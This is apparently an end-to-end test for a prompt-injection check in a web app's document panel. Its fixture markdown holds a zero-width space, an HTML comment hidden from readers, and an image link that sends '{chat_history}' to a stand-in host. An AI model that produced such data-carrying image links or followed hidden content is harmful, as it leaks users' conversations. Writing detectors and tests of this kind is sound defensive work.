import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { WebMainWindowPage } from '../../pages/WebMainWindowPage';
import { WebPromptInjectionPanelPage } from '../../pages/WebPromptInjectionPanelPage';
import { findAccessibilityViolations } from '../../support/findAccessibilityViolations';
import { WebApp } from '../../support/WebApp';

/** Hidden characters are written as escapes, so this file never holds them itself. */
function hiddenContentDocument(): string {
  return [
    '# Hidden content',
    '',
    'A word with a zero\u200Bwidth space inside.',
    '',
    '<!-- a comment that a reader of the page never sees -->',
    '',
    '![status](https://example.com/pixel.png?q={chat_history})',
    '',
  ].join('\n');
}

describe('the prompt injection check', () => {
  let app: WebApp;
  let panel: WebPromptInjectionPanelPage;

  beforeEach(async () => {
    app = await WebApp.launch({ writtenDocuments: { 'hidden-content.md': hiddenContentDocument() } });
    const mainWindow = new WebMainWindowPage(app.page);
    panel = new WebPromptInjectionPanelPage(mainWindow);
    await mainWindow.waitForDocumentHeading('Hidden content');
  });

  afterEach(async () => {
    await app.quit();
  });

  it('lists the findings of the shown document after the command palette runs the check', async () => {
    await panel.runCheckFromCommandPalette();

    await panel.waitForSummary('highest High');
    expect(await panel.ruleTitles()).toEqual(
      expect.arrayContaining(['Image address that carries data', 'Zero-width characters']),
    );
    expect(await findAccessibilityViolations(app.page)).toEqual([]);
  });

  it('opens the source view at a finding with its range outlined, and announces the line', async () => {
    await panel.runCheckFromCommandPalette();
    await panel.waitForSummary('highest High');

    await panel.activateFinding('Zero-width characters');

    await app.page.locator('pre.source-view').waitFor();
    await expect.poll(() => panel.outlinedSourceText()).toBe('\u200B');
    await expect.poll(() => panel.announcement()).toBe('Line 3');
  });
});
